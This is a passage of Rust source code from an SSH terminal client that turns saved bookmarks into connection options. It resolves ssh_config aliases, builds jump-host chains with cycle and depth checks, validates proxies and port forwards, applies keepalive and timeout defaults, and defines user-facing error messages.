//! The one function that turns a stored bookmark into `nekoterm_core::ssh` options.
//!
//! Pure: jump-host bookmark references are resolved through the `lookup` closure the
//! caller supplies (so it can run on a background thread with a snapshot of the store),
//! and secrets are not touched here (see `prompter`).

use nekoterm_core::ssh::{
    AuthMethod as CoreAuth, ConnectOptions, Endpoint, ForwardInfo, ForwardSpec, ForwardState,
    Proxy as CoreProxy, ResolvedHost, SshConfig, StrictHostKeyChecking, valid_host, valid_user,
};
use nekoterm_store::model::{AuthMethod, JumpHost, PortForward, Proxy as StoreProxy, SshSession};
use nekoterm_store::settings::AppSettings;
use nekoterm_store::util::has_control_chars;
use nekoterm_store::{Bookmark, Session};
use std::path::PathBuf;
use std::sync::Arc;

/// Longest jump chain we follow through bookmark references.
pub const MAX_JUMP_DEPTH: usize = 8;

/// Stored generic settings keys and bounds for SSH connection defaults.
pub const SSH_CONNECT_TIMEOUT_KEY: &str = "ui.ssh_connect_timeout_secs";
pub const SSH_KEEPALIVE_KEY: &str = "ui.ssh_keepalive_secs";
pub const DEFAULT_SSH_CONNECT_TIMEOUT_SECS: u64 = 15;
pub const MIN_SSH_CONNECT_TIMEOUT_SECS: u64 = 5;
pub const MAX_SSH_CONNECT_TIMEOUT_SECS: u64 = 120;
pub const DEFAULT_SSH_KEEPALIVE_SECS: u64 = 30;
pub const MAX_SSH_KEEPALIVE_SECS: u64 = 300;

fn read_clamped_u64(s: &AppSettings, key: &str, default: u64, min: u64, max: u64) -> u64 {
    let Some(v) = s.extra.get(key) else {
        return default;
    };
    let n = v.as_u64().or_else(|| v.as_i64().map(|n| n.max(0) as u64));
    n.map_or(default, |n| n.clamp(min, max))
}

/// Global default SSH connect timeout in seconds (`5..=120`, default `15`).
pub fn ssh_connect_timeout_secs(s: &AppSettings) -> u64 {
    read_clamped_u64(
        s,
        SSH_CONNECT_TIMEOUT_KEY,
        DEFAULT_SSH_CONNECT_TIMEOUT_SECS,
        MIN_SSH_CONNECT_TIMEOUT_SECS,
        MAX_SSH_CONNECT_TIMEOUT_SECS,
    )
}

/// Persist global default SSH connect timeout in seconds (default removes the key).
pub fn set_ssh_connect_timeout_secs(s: &mut AppSettings, secs: u64) {
    let v = secs.clamp(MIN_SSH_CONNECT_TIMEOUT_SECS, MAX_SSH_CONNECT_TIMEOUT_SECS);
    if v == DEFAULT_SSH_CONNECT_TIMEOUT_SECS {
        s.extra.remove(SSH_CONNECT_TIMEOUT_KEY);
    } else {
        s.extra
            .insert(SSH_CONNECT_TIMEOUT_KEY.to_string(), v.into());
    }
}

/// Global default SSH keepalive interval in seconds (`0..=300`, default `30`; `0` disables).
pub fn ssh_keepalive_secs(s: &AppSettings) -> u64 {
    read_clamped_u64(
        s,
        SSH_KEEPALIVE_KEY,
        DEFAULT_SSH_KEEPALIVE_SECS,
        0,
        MAX_SSH_KEEPALIVE_SECS,
    )
}

/// Persist global default SSH keepalive interval in seconds (default removes the key).
pub fn set_ssh_keepalive_secs(s: &mut AppSettings, secs: u64) {
    let v = secs.clamp(0, MAX_SSH_KEEPALIVE_SECS);
    if v == DEFAULT_SSH_KEEPALIVE_SECS {
        s.extra.remove(SSH_KEEPALIVE_KEY);
    } else {
        s.extra.insert(SSH_KEEPALIVE_KEY.to_string(), v.into());
    }
}

/// Apply global keepalive/timeout defaults onto `opts` whenever `ssh_config` did not set them
/// explicitly (`ServerAliveInterval` / `ConnectTimeout`).
pub fn apply_global_ssh_defaults(
    opts: &mut ConnectOptions,
    keepalive_explicit: bool,
    connect_timeout_explicit: bool,
    keepalive_default_secs: u64,
    connect_timeout_secs: u64,
) {
    if !keepalive_explicit {
        opts.keepalive_interval_secs =
            (keepalive_default_secs > 0).then_some(keepalive_default_secs);
    }
    if !connect_timeout_explicit {
        opts.connect_timeout_secs = connect_timeout_secs;
    }
}

/// What every bookmark connection inherits and the bookmark itself does not set.
///
/// Built in one place ([`PlanDefaults::from_ssh_config_with_settings`]) for every bookmark connection, so a
/// bookmark behaves like quick connect with respect to `~/.ssh/config`: the bookmark's host is
/// looked up as an alias exactly the way a typed host is (`SshConfig::resolve`, see
/// [`resolve_alias`]), which brings HostName, User, Port, IdentityFile, ProxyJump / ProxyCommand,
/// the host key settings and the rest of the per-host block. **A field the bookmark sets wins**
/// over the config's value (see [`plan_from_bookmark`] for what counts as set). Without a parsed
/// config (`config` is `None`: the file is missing or unreadable) the bookmark is used as written.
#[derive(Clone, Debug)]
pub struct PlanDefaults {
    /// The parsed ssh_config the plan resolves hosts through.
    pub config: Option<Arc<SshConfig>>,
    pub known_hosts: Option<PathBuf>,
    pub strict: StrictHostKeyChecking,
    pub hash_known_hosts: bool,
    pub keepalive_default_secs: u64,
    pub connect_timeout_secs: u64,
    /// Pure global UI defaults (`ui.ssh_keepalive_secs` / `ui.ssh_connect_timeout_secs`) kept
    /// separate from `GENERIC_ALIAS`-matched `ssh_config` blocks so excluded hosts (e.g. `Host !prod *`)
    /// fall back to the UI defaults rather than inheriting another block's directives.
    pub global_keepalive_secs: u64,
    pub global_connect_timeout_secs: u64,
}

impl Default for PlanDefaults {
    fn default() -> Self {
        PlanDefaults {
            config: None,
            known_hosts: None,
            strict: StrictHostKeyChecking::Ask,
            hash_known_hosts: false,
            keepalive_default_secs: DEFAULT_SSH_KEEPALIVE_SECS,
            connect_timeout_secs: DEFAULT_SSH_CONNECT_TIMEOUT_SECS,
            global_keepalive_secs: DEFAULT_SSH_KEEPALIVE_SECS,
            global_connect_timeout_secs: DEFAULT_SSH_CONNECT_TIMEOUT_SECS,
        }
    }
}

/// An alias no `Host` block names, so resolving it yields exactly the settings that apply to every host.
const GENERIC_ALIAS: &str = "nekoterm-defaults.invalid";

impl PlanDefaults {
    /// Defaults from the user's ssh_config (`NEKOTERM_SSH_CONFIG` or `~/.ssh/config`) seeded with
    /// global UI defaults from `settings` (`ui.ssh_connect_timeout_secs`, `ui.ssh_keepalive_secs`).
    /// Explicit `ssh_config` directives still override them.
    ///
    /// BLOCKING (a few `stat`s, and a parse when the file changed): call it on a worker thread,
    /// once per connection attempt; the plan then carries everything resolved from it.
    pub fn from_ssh_config_with_settings(settings: &AppSettings) -> PlanDefaults {
        match SshConfig::load_default_cached() {
            Ok(cfg) => PlanDefaults::from_shared_with_settings(cfg, Some(settings)),
            Err(_) => {
                let keepalive = ssh_keepalive_secs(settings);
                let timeout = ssh_connect_timeout_secs(settings);
                PlanDefaults {
                    keepalive_default_secs: keepalive,
                    connect_timeout_secs: timeout,
                    global_keepalive_secs: keepalive,
                    global_connect_timeout_secs: timeout,
                    ..PlanDefaults::default()
                }
            }
        }
    }

    /// The defaults a parsed config implies for every host.
    #[cfg(test)]
    pub fn from_config(cfg: &SshConfig) -> PlanDefaults {
        PlanDefaults::from_shared(Arc::new(cfg.clone()))
    }

    /// [`PlanDefaults::from_config`] for a config that is already shared (the cached one).
    #[cfg(test)]
    pub fn from_shared(cfg: Arc<SshConfig>) -> PlanDefaults {
        Self::from_shared_with_settings(cfg, None)
    }

    /// [`PlanDefaults::from_shared`] seeded with global UI defaults when `ssh_config` does not
    /// specify `ServerAliveInterval` / `ConnectTimeout` explicitly.
    pub fn from_shared_with_settings(
        cfg: Arc<SshConfig>,
        settings: Option<&AppSettings>,
    ) -> PlanDefaults {
        let global_ka = settings.map_or(DEFAULT_SSH_KEEPALIVE_SECS, ssh_keepalive_secs);
        let global_ct = settings.map_or(DEFAULT_SSH_CONNECT_TIMEOUT_SECS, ssh_connect_timeout_secs);
        let mut d = PlanDefaults {
            config: Some(cfg.clone()),
            keepalive_default_secs: global_ka,
            connect_timeout_secs: global_ct,
            global_keepalive_secs: global_ka,
            global_connect_timeout_secs: global_ct,
            ..PlanDefaults::default()
        };
        if let Ok(r) = cfg.resolve(GENERIC_ALIAS, None, None) {
            let o = r.options;
            d.known_hosts = o.known_hosts;
            d.strict = o.strict_host_key_checking;
            d.hash_known_hosts = o.hash_known_hosts;
            if r.keepalive_explicit {
                d.keepalive_default_secs = o.keepalive_interval_secs.unwrap_or(0);
            }
            if r.connect_timeout_explicit {
                d.connect_timeout_secs = o.connect_timeout_secs;
            }
        }
        d
    }
}

/// The one place a saved host is looked up in ssh_config, for connecting, for the saved-secret
/// binding and for the editor's "from ssh_config" hints: `ssh_config` resolves the bookmark's
/// host as an alias (what quick connect does with a typed host). What the bookmark sets explicitly
/// is passed as an override, so it wins: a non-empty user, a port other than 22 (22 is the
/// form's default and cannot be told from "not set").
pub fn resolve_alias(
    cfg: &SshConfig,
    host: &str,
    port: u16,
    user: &str,
) -> Result<ResolvedHost, nekoterm_core::ssh::SshError> {
    let user = user.trim();
    cfg.resolve(
        host.trim(),
        (!user.is_empty()).then_some(user),
        (port != 22).then_some(port),
    )
}

/// The `(host, port, user)` a saved SSH host really connects to: ssh_config applied, the
/// bookmark's explicit fields winning. This is what saved secrets are bound to
/// (`nekoterm_store::set_destination_resolver`), so a changed `HostName` in ssh_config makes a
/// saved password unusable instead of sending it to the new host. Falls back to the values as
/// written when there is no readable config or the alias does not resolve (the connection
/// itself refuses such a host).
pub fn resolved_destination(host: &str, port: u16, user: &str) -> (String, u16, String) {
    let raw = (host.to_string(), port, user.to_string());
    // Inside a store transaction (the mutex is held) the file is not touched: the last parse
    // stands (the store refreshes it just before it takes the mutex). Outside, the cache checks
    // the file's and its includes' mtime and size, so thousands of lookups parse once.
    let cfg = if nekoterm_store::secrets::store_lock_held() {
        SshConfig::cached_snapshot().map(|c| c.config().clone())
    } else {
        SshConfig::load_default_cached().ok()
    };
    let Some(cfg) = cfg else { return raw };
    match resolve_alias(&cfg, host, port, user) {
        Ok(r) => (
            r.options.target.host,
            r.options.target.port,
            r.options.target.user,
        ),
        Err(_) => raw,
    }
}

/// What ssh_config adds to a saved host, for the editor's "from ssh_config" hints.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ConfigHint {
    /// The `HostName` the alias resolves to.
    pub hostname: String,
    pub user: String,
    pub port: u16,
    pub identity_file: Option<String>,
    /// `ProxyJump` hosts, `user@host:port`, in order.
    pub jump: Vec<String>,
    pub proxy_command: bool,
    /// The `StrictHostKeyChecking` policy that applies to this host (`ask` when ssh_config sets none).
    pub strict: StrictHostKeyChecking,
}

impl ConfigHint {
    /// One line: only what the config contributes.
    pub fn describe(&self, alias: &str) -> String {
        let mut parts = Vec::new();
        if self.hostname != alias {
            parts.push(format!("HostName {}", self.hostname));
        }
        parts.push(format!("User {}", self.user));
        parts.push(format!("Port {}", self.port));
        if let Some(i) = &self.identity_file {
            parts.push(format!("IdentityFile {i}"));
        }
        if !self.jump.is_empty() {
            parts.push(format!("ProxyJump {}", self.jump.join(",")));
        }
        if self.proxy_command {
            parts.push("ProxyCommand".to_string());
        }
        // The policy in force, in words: `accept-new` and `no` add a new host's key without asking.
        if let Some(p) = strict_policy_text(self.strict) {
            parts.push(p.to_string());
        }
        // A bookmark's port of 22 is the form's default and cannot be told from "not set", so
        // ssh_config's Port applies then (`resolve_alias`): do not claim the bookmark wins.
        let tail = if self.port != 22 {
            format!(
                "What this bookmark sets itself wins, except its port: 22 counts as not set, so Port {} from ssh_config is used unless you enter another port.",
                self.port
            )
        } else {
            "What this bookmark sets itself wins.".to_string()
        };
        format!("from ssh_config: {}. {tail}", parts.join(", "))
    }
}

/// The editor's words for a host-key policy that is not the default `ask`: what it does with a
/// host key that is not in known_hosts. `None` for `ask` (nothing to say: the user is asked).
/// Pure.
pub fn strict_policy_text(p: StrictHostKeyChecking) -> Option<&'static str> {
    match p {
        StrictHostKeyChecking::Ask => None,
        StrictHostKeyChecking::Yes => {
            Some("StrictHostKeyChecking yes (a host key not in known_hosts is refused)")
        }
        StrictHostKeyChecking::AcceptNew => Some(
            "StrictHostKeyChecking accept-new (a new host's key is added to known_hosts without asking)",
        ),
        StrictHostKeyChecking::No => Some(
            "StrictHostKeyChecking no (a new host's key is added without asking, a changed one only after you confirm)",
        ),
    }
}
/// What ssh_config says about `host` (as an alias), if it says anything: `None` when
/// there is no readable config or nothing in it applies. Only the config's own values count (what
/// the bookmark sets itself is not passed in), so typing a port or user in the form does not make
/// an unrelated host look configured. BLOCKING (reads files).
pub fn config_hint(host: &str) -> Option<ConfigHint> {
    let cfg = SshConfig::load_default_cached().ok()?;
    config_hint_from(&cfg, host)
}

/// [`config_hint`] for a config already parsed.
pub fn config_hint_from(cfg: &SshConfig, host: &str) -> Option<ConfigHint> {
    let host = host.trim();
    if host.is_empty() {
        return None;
    }
    let r = resolve_alias(cfg, host, 22, "").ok()?;
    let o = r.options;
    let matched = cfg.has_alias(host)
        || o.target.host != host
        || !o.target.identity_files.is_empty()
        || !o.jumps.is_empty()
        || o.proxy.is_some()
        || o.target.port != 22
        || o.strict_host_key_checking != StrictHostKeyChecking::Ask;
    matched.then(|| ConfigHint {
        hostname: o.target.host.clone(),
        user: o.target.user.clone(),
        port: o.target.port,
        identity_file: o
            .target
            .identity_files
            .first()
            .map(|p| p.display().to_string()),
        jump: o
            .jumps
            .iter()
            .map(|j| format!("{}@{}:{}", j.user, j.host, j.port))
            .collect(),
        proxy_command: matches!(o.proxy, Some(CoreProxy::Command { .. })),
        strict: o.strict_host_key_checking,
    })
}

/// Which stored secrets belong to one hop (jump hops in order, the target last).
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct HopRef {
    pub index: usize,
    /// The bookmark whose secrets this hop uses (the referenced bookmark, or the one
    /// that holds the inline host, or the target bookmark itself). **Empty for a jump host that
    /// came from ssh_config** (`ProxyJump`): it has no saved secrets, and in particular must
    /// never be given the target bookmark's.
    pub owner: String,
    /// Set for an inline jump host: its secrets live under `hop.<id>.*`.
    pub inline_id: Option<String>,
    /// Set when the hop is another saved bookmark.
    pub bookmark_id: Option<String>,
    pub label: String,
    /// Where this hop's login goes, as **resolved once when the plan was made** (ssh_config
    /// applied, the bookmark's explicit fields winning). Saved secrets are checked against this
    /// and nothing else, so a config edit after the plan cannot change what they are bound to.
    /// `None` for a hop that came from ssh_config (no saved secrets).
    pub dest: Option<nekoterm_store::Destination>,
}

#[derive(Clone, Debug)]
pub struct ConnectPlan {
    pub options: ConnectOptions,
    /// Typed into the shell after login (`cd -- 'dir'`, then the startup command), CR terminated.
    pub post_login: Option<String>,
    /// Things worth telling the user about this connection (none today; kept for the tab's notice line).
    pub warnings: Vec<String>,
    pub title: String,
    pub hops: Vec<HopRef>,
    /// Bookmark id that owns `options.proxy` (`b.id` when the target bookmark defines its own
    /// proxy, or the first jump-host bookmark's id when inherited from it). `None` when the proxy
    /// comes from `ssh_config` or there is no proxy.
    pub proxy_owner: Option<String>,
    /// X11 forwarding this connection asks for and where that came from. `options.forward_x11`
    /// stays off in the plan: the tab switches it on at connect time, when it knows whether
    /// there is a local display, and decides trusted or restricted once the host key is known.
    pub x11: crate::x11::Plan,
    /// SSH agent forwarding this connection asks for and where that came from. `options.forward_agent`
    /// stays off in the plan: the tab checks endpoint availability and host-key consent first.
    pub agent_forwarding: crate::agent_fwd::Plan,
    /// Mosh or Eternal Terminal, when the bookmark asks for one.
    pub resilient: Option<crate::resilient::Plan>,
}

impl ConnectPlan {
    /// The destination of the login to the target (the last hop), as resolved for this plan.
    pub fn target_destination(&self) -> Option<&nekoterm_store::Destination> {
        self.hops.last().and_then(|h| h.dest.as_ref())
    }
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub enum PlanError {
    NotSsh(String),
    /// A transport a newer version added: plain SSH instead would not be what the bookmark says.
    NewerTransport,
    EmptyHost {
        title: String,
    },
    InvalidHost {
        title: String,
        host: String,
    },
    InvalidUser {
        title: String,
        user: String,
    },
    DanglingJump {
        from_title: String,
        bookmark_id: String,
    },
    JumpNotSsh {
        from_title: String,
        jump_title: String,
        kind: String,
    },
    JumpCycle {
        title: String,
    },
    JumpTooDeep {
        title: String,
    },
    /// A jump host that is a saved bookmark has its own proxy, which cannot be honoured.
    JumpProxy {
        title: String,
        jump_title: String,
        why: &'static str,
    },
    /// Hosts of one connection disagree on `legacy_algorithms`, which the engine applies to the whole connection.
    LegacyMismatch {
        title: String,
        legacy: String,
        modern: String,
    },
    /// Start directory or startup input holding control characters (one line of plain text only).
    ControlChars {
        title: String,
        field: &'static str,
    },
    BadForward {
        title: String,
        why: &'static str,
    },
    BadProxy {
        title: String,
        why: &'static str,
    },
    /// ssh_config could not be applied to this host (a bad `HostName`, a `ProxyJump` loop, ...).
    SshConfig {
        title: String,
        why: String,
    },
}

impl std::fmt::Display for PlanError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        use PlanError::*;
        match self {
            NewerTransport => f.write_str(crate::resilient::NEEDS_NEWER),
            NotSsh(k) => write!(
                f,
                "this bookmark is a {k} session, which cannot be opened as SSH"
            ),
            EmptyHost { title } => write!(f, "\"{title}\" has no host"),
            InvalidHost { title, host } => {
                write!(f, "\"{title}\": \"{host}\" is not a valid host name")
            }
            InvalidUser { title, user } if user.is_empty() => {
                write!(f, "\"{title}\" has no user name")
            }
            InvalidUser { title, user } => {
                write!(f, "\"{title}\": \"{user}\" is not a valid user name")
            }
            DanglingJump {
                from_title,
                bookmark_id,
            } => write!(
                f,
                "\"{from_title}\" jumps through a bookmark that no longer exists (id {bookmark_id}). Edit the jump chain and pick another host"
            ),
            JumpNotSsh {
                from_title,
                jump_title,
                kind,
            } => {
                write!(
                    f,
                    "\"{from_title}\" jumps through \"{jump_title}\", which is a {kind} bookmark, not SSH"
                )
            }
            JumpCycle { title } => write!(
                f,
                "the jump chain of \"{title}\" loops back to a bookmark already in the chain"
            ),
            JumpTooDeep { title } => write!(
                f,
                "the jump chain of \"{title}\" is longer than {MAX_JUMP_DEPTH} bookmarks"
            ),
            JumpProxy {
                title,
                jump_title,
                why,
            } => write!(
                f,
                "\"{title}\" jumps through \"{jump_title}\", which has a proxy of its own: {why}"
            ),
            LegacyMismatch {
                title,
                legacy,
                modern,
            } => write!(
                f,
                "\"{title}\": \"{legacy}\" needs legacy algorithms but \"{modern}\" does not. Legacy algorithms apply to the whole connection and would also weaken \"{modern}\"; this is not supported. Give every host of the chain the same setting"
            ),
            ControlChars { title, field } => write!(
                f,
                "\"{title}\": the {field} contains control characters; it must be one line of plain text"
            ),
            BadForward { title, why } => write!(f, "\"{title}\": {why}"),
            BadProxy { title, why } => write!(f, "\"{title}\": {why}"),
            SshConfig { title, why } => write!(
                f,
                "\"{title}\": ~/.ssh/config cannot be applied to this host: {why}"
            ),
        }
    }
}

impl std::error::Error for PlanError {}

/// Single-quote a string for a POSIX shell.
pub fn shell_quote(s: &str) -> String {
    let mut out = String::with_capacity(s.len() + 2);
    out.push('\'');
    for c in s.chars() {
        if c == '\'' {
            out.push_str("'\\''");
        } else {
            out.push(c);
        }
    }
    out.push('\'');
    out
}

fn map_auth(use_agent: bool, order: &[AuthMethod]) -> Vec<CoreAuth> {
    let mut v = Vec::new();
    let mut push = |m: CoreAuth| {
        if !v.contains(&m) {
            v.push(m);
        }
    };
    if use_agent {
        push(CoreAuth::Agent);
    }
    for m in order {
        push(match m {
            AuthMethod::PublicKey => CoreAuth::PublicKey,
            AuthMethod::Password => CoreAuth::Password,
            AuthMethod::KeyboardInteractive => CoreAuth::KeyboardInteractive,
        });
    }
    v
}

fn non_empty(s: &Option<String>) -> Option<&str> {
    s.as_deref().map(str::trim).filter(|s| !s.is_empty())
}

fn check_names(title: &str, host: &str, user: &str) -> Result<(), PlanError> {
    let host = host.trim();
    if host.is_empty() {
        return Err(PlanError::EmptyHost {
            title: title.into(),
        });
    }
    if !valid_host(host) {
        return Err(PlanError::InvalidHost {
            title: title.into(),
            host: host.into(),
        });
    }
    if !valid_user(user.trim()) {
        return Err(PlanError::InvalidUser {
            title: title.into(),
            user: user.trim().into(),
        });
    }
    Ok(())
}

/// A saved host as an endpoint, with what ssh_config says about it (`cfg`) merged in under the
/// bookmark's own settings. The second value is the whole resolved block (for the target:
/// jump hosts, proxy, host key policy, keepalive, forwards, ...); `None` without a config.
fn endpoint_of_session(
    title: &str,
    s: &SshSession,
    cfg: Option<&SshConfig>,
) -> Result<(Endpoint, Option<ResolvedHost>), PlanError> {
    let resolved = match cfg {
        Some(c) => Some(resolve_alias(c, &s.host, s.port, &s.username).map_err(|e| {
            PlanError::SshConfig {
                title: title.into(),
                why: e.to_string(),
            }
        })?),
        None => None,
    };
    let preferred_auth_explicit = resolved.as_ref().is_some_and(|r| r.preferred_auth_explicit);
    let mut ep = match &resolved {
        Some(r) => r.options.target.clone(),
        None => Endpoint::new(s.host.trim(), s.port, s.username.trim()),
    };
    check_names(title, &ep.host, &ep.user)?;
    // Authentication: a bookmark that was changed keeps its own order. One left at the defaults
    // (agent on, the default order) takes what ssh_config switches off (PubkeyAuthentication,
    // PasswordAuthentication, ...) and an explicit PreferredAuthentications for the host. Without
    // that line it keeps the store's order, password before keyboard-interactive, so a saved
    // password is used before a PAM server's "Password:" prompt (owner report, rc.4). The core's
    // default (OpenSSH's order, keyboard-interactive first) is for typed addresses only.
    let defaults = s.use_agent && s.auth_order == nekoterm_store::model::default_auth_order();
    if resolved.is_none() || !defaults {
        ep.auth = map_auth(s.use_agent, &s.auth_order);
    } else if !preferred_auth_explicit {
        let store_order = map_auth(s.use_agent, &s.auth_order);
        // Stable: the methods ssh_config left on, in the store's order.
        ep.auth.sort_by_key(|m| {
            store_order
                .iter()
                .position(|x| x == m)
                .unwrap_or(usize::MAX)
        });
    }
    if let Some(k) = non_empty(&s.key_path) {
        ep.identity_files = vec![PathBuf::from(k)];
        ep.identities_only = true;
    }
    if let Some(c) = non_empty(&s.certificate_path) {
        ep.certificate_files = vec![PathBuf::from(c)];
    }
    if let Some(a) = non_empty(&s.agent_path) {
        ep.agent_socket = Some(PathBuf::from(a));
    }
    Ok((ep, resolved))
}

/// One hop on the way: its endpoint, who owns its secrets, and what the engine cannot take per hop.
struct Hop {
    ep: Endpoint,
    r: HopRef,
    /// The hop bookmark's own proxy (saved-bookmark hops only).
    proxy: Option<StoreProxy>,
    legacy: bool,
    title: String,
}

/// Hard cap on total expanded hops across a jump-host DAG to prevent exponential blowup.
const MAX_TOTAL_HOPS: usize = 16;

/// Jump hops of `b` (and, first, of every bookmark it references), in traversal order.
fn collect_hops(
    b: &Bookmark,
    s: &SshSession,
    lookup: &dyn Fn(&str) -> Option<Bookmark>,
    cfg: Option<&SshConfig>,
    chain: &mut Vec<String>,
    out: &mut Vec<Hop>,
) -> Result<(), PlanError> {
    for j in &s.jump_chain {
        if out.len() >= MAX_TOTAL_HOPS {
            return Err(PlanError::JumpTooDeep {
                title: b.title.clone(),
            });
        }
        match j {
            JumpHost::Inline(h) => {
                check_names(&b.title, &h.host, &h.username)?;
                let mut ep = Endpoint::new(h.host.trim(), h.port, h.username.trim());
                ep.auth = map_auth(h.use_agent, &h.auth_order);
                if let Some(k) = non_empty(&h.key_path) {
                    ep.identity_files = vec![PathBuf::from(k)];
                    ep.identities_only = true;
                }
                out.push(Hop {
                    ep,
                    r: HopRef {
                        index: 0,
                        owner: b.id.clone(),
                        inline_id: Some(h.id.clone()),
                        bookmark_id: None,
                        label: format!("{}@{}", h.username.trim(), h.host.trim()),
                        dest: Some(nekoterm_store::Destination::new(
                            &h.host,
                            h.port,
                            &h.username,
                        )),
                    },
                    proxy: None,
                    legacy: false,
                    title: format!("{}@{}", h.username.trim(), h.host.trim()),
                });
            }
            JumpHost::Bookmark { bookmark_id } => {
                let Some(jb) = lookup(bookmark_id) else {
                    return Err(PlanError::DanglingJump {
                        from_title: b.title.clone(),
                        bookmark_id: bookmark_id.clone(),
                    });
                };
                let Session::Ssh(js) = &jb.session else {
                    return Err(PlanError::JumpNotSsh {
                        from_title: b.title.clone(),
                        jump_title: jb.title.clone(),
                        kind: jb.kind_str(),
                    });
                };
                if chain.contains(&jb.id) {
                    return Err(PlanError::JumpCycle {
                        title: b.title.clone(),
                    });
                }
                if chain.len() > MAX_JUMP_DEPTH {
                    return Err(PlanError::JumpTooDeep {
                        title: b.title.clone(),
                    });
                }
                chain.push(jb.id.clone());
                collect_hops(&jb, js, lookup, cfg, chain, out)?;
                chain.pop();
                if out.len() >= MAX_TOTAL_HOPS {
                    return Err(PlanError::JumpTooDeep {
                        title: b.title.clone(),
                    });
                }
                // A saved jump host is looked up in ssh_config like any saved host. Only its
                // endpoint counts: its own ProxyJump / proxy are not applied to a hop.
                let (ep, resolved) = endpoint_of_session(&jb.title, js, cfg)?;
                let dest = nekoterm_store::Destination::new(&ep.host, ep.port, &ep.user);
                out.push(Hop {
                    ep,
                    r: HopRef {
                        index: 0,
                        owner: jb.id.clone(),
                        inline_id: None,
                        bookmark_id: Some(jb.id.clone()),
                        label: jb.title.clone(),
                        dest: Some(dest),
                    },
                    proxy: js.proxy.clone(),
                    legacy: js.legacy_algorithms
                        || resolved
                            .as_ref()
                            .is_some_and(|r| r.options.legacy_algorithms),
                    title: jb.title.clone(),
                });
            }
        }
    }
    Ok(())
}

/// The engine proxy for a stored one; a bad host or an empty command is refused here.
fn core_proxy(title: &str, p: &StoreProxy) -> Result<CoreProxy, PlanError> {
    let bad = |why| PlanError::BadProxy {
        title: title.into(),
        why,
    };
    Ok(match p {
        StoreProxy::Socks5 {
            host,
            port,
            username,
        }
        | StoreProxy::Http {
            host,
            port,
            username,
        } => {
            if !valid_host(host.trim()) {
                return Err(PlanError::InvalidHost {
                    title: title.into(),
                    host: host.clone(),
                });
            }
            let (host, port) = (host.trim().to_string(), *port);
            let username = username.clone().filter(|u| !u.is_empty());
            if matches!(p, StoreProxy::Socks5 { .. }) {
                CoreProxy::Socks5 {
                    host,
                    port,
                    username,
                    password: None,
                }
            } else {
                CoreProxy::HttpConnect {
                    host,
                    port,
                    username,
                    password: None,
                }
            }
        }
        StoreProxy::Command { command } => {
            if command.trim().is_empty() {
                return Err(bad("the proxy command is empty"));
            }
            if has_control_chars(command) {
                return Err(bad("the proxy command contains control characters"));
            }
            CoreProxy::Command {
                command: command.trim().to_string(),
                name: None,
            }
        }
    })
}

fn core_forward(title: &str, f: &PortForward) -> Result<ForwardSpec, PlanError> {
    if let Some(why) = f.problem() {
        return Err(PlanError::BadForward {
            title: title.into(),
            why,
        });
    }
    let bind_host = f.bind_host().map(|h| h.trim().to_string());
    Ok(match f {
        PortForward::Local {
            bind_port,
            dest_host,
            dest_port,
            ..
        } => ForwardSpec::Local {
            bind_host,
            bind_port: *bind_port,
            dest_host: dest_host.trim().into(),
            dest_port: *dest_port,
        },
        PortForward::Remote {
            bind_port,
            dest_host,
            dest_port,
            ..
        } => ForwardSpec::Remote {
            bind_host,
            bind_port: *bind_port,
            dest_host: dest_host.trim().into(),
            dest_port: *dest_port,
        },
        PortForward::Dynamic { bind_port, .. } => ForwardSpec::Dynamic {
            bind_host,
            bind_port: *bind_port,
        },
    })
}

/// Map a stored SSH bookmark to connection options.
///
/// **ssh_config.** With a parsed config in `d`, the bookmark's host is looked up as an alias the
/// way quick connect looks up a typed host ([`resolve_alias`]): HostName, User, Port, IdentityFile,
/// IdentityAgent, PreferredAuthentications, ProxyJump / ProxyCommand, ServerAlive*, the host key
/// settings, SetEnv, forwards, RemoteCommand and legacy algorithms come from the matching blocks.
/// **What the bookmark sets wins**: a non-empty user, a port other than 22, a key file, a
/// certificate, an agent socket, non-default authentication settings, a keepalive or its max, its
/// own forwards (added to the config's) and env (overriding the same names). The connection path
/// is one unit: jump hosts and proxy are the bookmark's own when it sets any (a proxy, or a jump
/// chain), otherwise ssh_config's (ProxyJump hosts come without saved secrets).
///
/// The engine applies a proxy to the first TCP connection only and one `legacy_algorithms` to the
/// whole connection, so what a jump-host bookmark says about them is honoured where that is true
/// and refused otherwise, never dropped silently:
/// * a jump bookmark's proxy is used when that host is the first hop and the target bookmark has no
///   proxy of its own (the same proxy is fine); in any other place it is an error;
/// * `legacy_algorithms` must agree across every host of the chain (an inline host has it off).
pub fn plan_from_bookmark(
    b: &Bookmark,
    lookup: &dyn Fn(&str) -> Option<Bookmark>,
    d: &PlanDefaults,
) -> Result<ConnectPlan, PlanError> {
    let Session::Ssh(s) = &b.session else {
        return Err(PlanError::NotSsh(b.kind_str()));
    };
    let cfg = d.config.as_deref();
    let (target, from_cfg) = endpoint_of_session(&b.title, s, cfg)?;
    // The resolved block is the starting point; without one, the plain defaults.
    let mut opts = match from_cfg {
        Some(r) => {
            let mut o = r.options;
            apply_global_ssh_defaults(
                &mut o,
                r.keepalive_explicit,
                r.connect_timeout_explicit,
                d.global_keepalive_secs,
                d.global_connect_timeout_secs,
            );
            o
        }
        None => ConnectOptions {
            keepalive_interval_secs: (d.keepalive_default_secs > 0)
                .then_some(d.keepalive_default_secs),
            connect_timeout_secs: d.connect_timeout_secs,
            known_hosts: d.known_hosts.clone(),
            strict_host_key_checking: d.strict,
            hash_known_hosts: d.hash_known_hosts,
            ..ConnectOptions::default()
        },
    };
    // The bookmark's own X11 setting is the only thing that decides (`crate::x11::Plan`): Off means
    // off, whatever ssh_config says for this host (`Host * / ForwardX11 yes` is common). The
    // options leave here with forwarding off too: the tab switches it on when the plan asks for
    // it, there is a local display and the platform offers it, and decides trusted or restricted
    // once the host key is known.
    let resilient = crate::resilient::Plan::new(&s.transport, &s.transport_options)
        .map_err(|_| PlanError::NewerTransport)?;
    let x11_plan = crate::x11::Plan::for_bookmark(s.x11);
    force_x11_off(&mut opts);
    let agent_fwd_plan = crate::agent_fwd::Plan::for_bookmark(s.agent_forwarding);
    force_agent_forward_off(&mut opts);
    let config_jumps = std::mem::take(&mut opts.jumps);
    let config_proxy = opts.proxy.take();
    opts.target = Endpoint::default();

    let mut chain = vec![b.id.clone()];
    let mut hops: Vec<Hop> = Vec::new();
    collect_hops(b, s, lookup, cfg, &mut chain, &mut hops)?;

